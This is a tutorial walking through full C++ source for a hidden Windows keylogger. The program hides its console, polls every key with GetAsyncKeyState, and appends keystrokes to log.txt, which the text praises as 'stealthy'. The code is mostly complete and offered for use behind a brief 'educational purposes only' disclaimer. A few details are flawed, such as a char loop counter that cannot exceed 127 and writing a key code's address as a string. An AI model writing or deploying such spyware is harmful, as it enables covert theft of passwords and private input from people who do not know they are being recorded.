# Introduction to Keyloggers :
Key loggers also known as keystroke loggers, may be defined as the recording of the key pressed on a system and saved it to a file, and the that file is accessed by the person using this malware. Key logger can be software or can be hardware.

# Disclaimer : please do not misuse these codes for malicious purposes! These codes are published for educational purposes only.


# Goal : create a simple keylogger program

## Header Files and Namespace
```c++
#include <iostream>
#include <Windows.h>
using namespace std;
```
* #include <iostream>: Includes the standard input/output library for C++.
* #include <Windows.h>: Includes the Windows API, which provides functions for interacting with the operating system (e.g., detecting key presses).
* using namespace std;: Allows the use of standard C++ functions without the std:: prefix.

## Save function Declaration
```c++
int Save(int _key, const char *file);
```
Function takes two arguments:
* _key: The key code of the pressed key.
* file: The name of the file where the key will be logged.

## Main function
```c++
int main(){
    FreeConsole();
    char i;
    while (true){
        Sleep(10);
        for (i = 8; i <= 255; i++){
            if (GetAsyncKeyState(i) == -32767){
                Save(i, "log.txt");
            }
        }
    }
    return 0;
}
```
* **FreeConsole();**:  Hides the console window so the program runs in the background without being visible to the user.
* **char i;**:  Declares a variable i to store key codes.
* **while (true)**:  Creates an infinite loop to continuously monitor key presses.
* **Sleep(10);**:  Pauses the program for 10 milliseconds to reduce CPU usage.
* **for (i = 8; i <= 255; i++)**:  Loops through all possible key codes (8 to 255).
* **GetAsyncKeyState(i) == -32767**:  Checks if the key with code i is currently pressed.
* **GetAsyncKeyState** is a Windows API function that returns the state of a key.
* **-32767**  indicates that the key was pressed (most significant bit is set).
* **Save(i, "log.txt");**:  Calls the Save function to log the pressed key to log.txt.

## Save function
```c++
int Save(int _key, const char *file){
    cout << _key << endl;
    Sleep(10);
    FILE *OUTPUT_FILE;
    OUTPUT_FILE = fopen(file, "a+");
    if(_key == VK_SHIFT){
        fprintf( OUTPUT_FILE, "%s", "[SHIFT]");
    }
    else if (_key == VK_BACK){
        fprintf( OUTPUT_FILE, "%s", "[BACK]");
    }
    else if (_key == VK_LBUTTON){
        fprintf( OUTPUT_FILE, "%s", "[LBUTTON]");
    }
    else if (_key == VK_RETURN){
        fprintf( OUTPUT_FILE, "%s", "[RETURN]");
    }
    else if (_key == VK_ESCAPE){
        fprintf( OUTPUT_FILE, "%s", "[ESCAPE]");
    }
    else {
         fprintf(OUTPUT_FILE, "%s", &_key);
    }
    fclose(OUTPUT_FILE);
    return 0;
}
```
* **cout << _key << endl;**: Prints the key code to the console (for debugging purposes).
* **Sleep(10);**: Pauses the program for 10 milliseconds.
* **FILE *OUTPUT_FILE;**: Declares a file pointer.
* **OUTPUT_FILE = fopen(file, "a+");**: Opens the file log.txt in append mode (a+), so new keys are added to the end of the file.
* **if(_key == VK_SHIFT)**: Checks if the pressed key is the Shift key.
> * **VK_SHIFT** is a virtual key code for the Shift key.
> * If true, writes [SHIFT] to the file.
* Similar checks are performed for other special keys:
> * VK_BACK: Backspace key.
> * VK_LBUTTON: Left mouse button.
> * VK_RETURN: Enter key.
> * VK_ESCAPE: Escape key.
* else: For all other keys, writes the key code directly to the file.
* **fclose(OUTPUT_FILE);**: Closes the file after writing.
*** return 0;**: Indicates the function executed successfully.

## log.txt file
This keylogger continuously monitors keyboard input and logs the pressed keys into a file named log.txt, thereby 'catching' the keys pressed.
It uses the Windows API to detect key presses and handles special keys with specific labels. The program runs in the background without a visible console, making it stealthy.

# Source youtube : click [here](https://youtu.be/sLeM686uLY0?si=vkhD270x0BxeVrqH) 
